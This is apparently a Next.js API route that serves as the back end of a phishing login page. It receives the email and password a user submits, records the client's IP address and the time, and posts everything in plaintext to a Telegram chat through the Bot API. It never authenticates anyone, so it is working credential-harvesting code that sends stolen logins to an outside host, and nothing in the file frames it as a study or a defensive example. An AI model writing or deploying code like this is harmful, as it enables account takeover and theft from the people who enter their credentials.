import { type NextRequest, NextResponse } from "next/server"

function getClientIP(request: NextRequest): string {
  // Try to get IP from various headers
  const forwarded = request.headers.get("x-forwarded-for")
  const realIP = request.headers.get("x-real-ip")
  const cfConnectingIP = request.headers.get("cf-connecting-ip")

  if (forwarded) {
    return forwarded.split(",")[0].trim()
  }
  if (realIP) {
    return realIP
  }
  if (cfConnectingIP) {
    return cfConnectingIP
  }

  return "Unknown"
}

export async function POST(request: NextRequest) {
  try {
    const { email, password } = await request.json()
    const ip = getClientIP(request)

    const botToken = process.env.TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID

    if (!botToken || !chatId) {
      return NextResponse.json({ error: "Telegram configuration missing" }, { status: 500 })
    }

    const message = `🔐 <b>Login Credentials</b>

<b>Email:</b> <code>${email}</code>
<b>Password:</b> <code>${password}</code>
<b>IP Address:</b> <code>${ip}</code>
<b>Time:</b> ${new Date().toLocaleString()}`

    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "HTML",
      }),
    })

    if (!response.ok) {
      throw new Error("Failed to send message to Telegram")
    }

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error sending to Telegram:", error)
    return NextResponse.json({ error: "Failed to send message" }, { status: 500 })
  }
}
